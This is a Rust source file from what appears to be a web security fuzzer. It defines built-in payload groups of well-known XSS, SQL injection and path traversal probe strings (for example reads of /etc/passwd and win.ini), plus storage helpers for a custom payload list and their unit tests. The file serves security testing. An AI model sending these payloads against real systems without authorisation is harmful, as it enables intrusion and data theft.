//! The payload library's pure logic: the built-in groups and the custom
//! list's storage format. All pure, `no_std`, no dependencies, so the
//! component imports nothing but the host's `storage`. Kept in its own
//! crate so the logic is unit-tested on the host, away from the
//! WebAssembly glue.

#![cfg_attr(not(test), no_std)]

extern crate alloc;
use alloc::vec::Vec;

/// The built-in payload groups the generator offers, besides `custom`.
pub const GROUPS: &[&str] = &["xss", "sqli", "traversal"];

/// The storage key the custom list is kept under.
pub const CUSTOM_KEY: &str = "custom";

/// The built-in payloads for a group, or `None` for an unknown group.
/// These are the standard, well-known probe strings a tester marks into a
/// request; the fuzzer sends them, scope-checked, like any other payload.
pub fn builtin(group: &str) -> Option<&'static [&'static str]> {
    Some(match group {
        "xss" => &[
            "<script>alert(1)</script>",
            "\"><svg onload=alert(1)>",
            "'\"><img src=x onerror=alert(1)>",
            "javascript:alert(1)",
        ],
        "sqli" => &[
            "' OR '1'='1",
            "' OR 1=1-- -",
            "1' AND SLEEP(5)-- -",
            "' UNION SELECT NULL-- -",
        ],
        "traversal" => &[
            "../../../../etc/passwd",
            "..\\..\\..\\..\\windows\\win.ini",
            "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "....//....//etc/passwd",
        ],
        _ => return None,
    })
}

/// The custom payloads kept in storage, one per line (LF separated). Empty
/// lines are dropped, so the list has no blanks.
pub fn split_custom(bytes: &[u8]) -> Vec<&[u8]> {
    bytes
        .split(|b| *b == b'\n')
        .filter(|line| !line.is_empty())
        .collect()
}

/// The stored bytes after adding `value` (trimmed of surrounding spaces and
/// newlines), unless it is empty or already present. Returns `None` when
/// there is nothing to add, so the caller can skip the write.
pub fn add_custom(existing: &[u8], value: &str) -> Option<Vec<u8>> {
    let value = value.trim().trim_matches('\n');
    if value.is_empty() {
        return None;
    }
    let v = value.as_bytes();
    if split_custom(existing).contains(&v) {
        return None;
    }
    let mut out = Vec::with_capacity(existing.len() + v.len() + 1);
    out.extend_from_slice(existing);
    if !out.is_empty() && !out.ends_with(b"\n") {
        out.push(b'\n');
    }
    out.extend_from_slice(v);
    Some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builtin_groups_resolve() {
        for g in GROUPS {
            assert!(builtin(g).is_some(), "{g}");
            assert!(!builtin(g).unwrap().is_empty());
        }
        assert!(builtin("custom").is_none());
        assert!(builtin("nope").is_none());
    }

    #[test]
    fn custom_list_round_trips() {
        let mut bytes = Vec::new();
        for v in ["a", "b", "a", "  c  ", ""] {
            if let Some(next) = add_custom(&bytes, v) {
                bytes = next;
            }
        }
        let items: Vec<&[u8]> = split_custom(&bytes);
        assert_eq!(items, [b"a".as_slice(), b"b".as_slice(), b"c".as_slice()]);
        // A duplicate or blank adds nothing.
        assert!(add_custom(&bytes, "a").is_none());
        assert!(add_custom(&bytes, "   ").is_none());
    }
}
